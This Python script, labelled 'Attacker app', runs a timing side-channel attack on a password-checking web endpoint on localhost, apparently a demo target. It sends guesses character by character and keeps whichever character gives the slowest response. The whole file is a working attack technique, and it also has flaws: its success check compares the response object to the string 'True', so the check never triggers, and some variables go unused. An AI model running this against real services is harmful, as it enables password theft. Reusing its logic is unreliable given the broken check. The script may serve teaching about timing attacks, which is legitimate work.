import time
from numpy import mean
import requests 
import random
import argparse

URL = "http://127.0.0.1:5000/validate_password"


parser = argparse.ArgumentParser(description='Attacker app')
parser.add_argument('--iter', action="store", dest='iter', default=3)
args = parser.parse_args()

ITER = int(args.iter)

reference_time = []
for i in range(1,10):
    time_start = time.time()
    response = requests.post(URL, json={"user_input": ""})
    time_end = time.time()
    reference_time.append(time_end - time_start)

mean_reference_time = sum(reference_time) / len(reference_time)
print("Mean reference time: ", mean_reference_time)

char_list = list('_abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()')
char_time_index = {char: [] for char in char_list}
validated_chars = ""
last_validated_char_number = 0
brutforce_password = ""
char_index = 0
run_mean_time = 0
last_run_mean_time = 0
all_runs_mean_times = []





while True:
    for i in range(0, ITER):
        for char_index in range(0, len(char_list)):
            brutforce_password = validated_chars + char_list[char_index] + "_" * (len(validated_chars) + 1)
            time_start = time.perf_counter_ns()
            response = requests.post(URL, json={"user_input": brutforce_password})
            time_end = time.perf_counter_ns()
            run_time = time_end - time_start
            char_time_index[char_list[char_index]].append(run_time)

    selected_char_index = max(char_time_index, key=lambda k: mean(char_time_index[k]))
    validated_chars += selected_char_index
    char_index += 1

    all_times = [t for times in char_time_index.values() for t in times]
    run_mean_time = sum(all_times) / len(all_times)
    all_runs_mean_times.append(run_mean_time)
    print(int(run_mean_time))
    if response == "True":
        print("Password found: ", brutforce_password)
        break   
    else:
        print("Found so far: ", validated_chars)
    if run_mean_time *1.1 < last_run_mean_time:
        validated_chars = validated_chars[:-3]
        last_run_mean_time = run_mean_time = 0
        print(f"Mean time decreased, resetting to {validated_chars}")
    elif run_mean_time * 0.995 < last_run_mean_time:
        validated_chars = validated_chars[:-2]
        last_run_mean_time = run_mean_time = 0
        print(f"Mean time did not increase, resetting to {validated_chars}") 
    elif len(all_runs_mean_times) > 6 and all_runs_mean_times[-6] * 0.99 < all_runs_mean_times[-1]:
        validated_chars = ""
        print(f"Mean time decreased significantly, resetting.")
        all_runs_mean_times = all_runs_mean_times[:-6]
    else:
        last_run_mean_time = run_mean_time
        char_time_index = {char: [] for char in char_list}
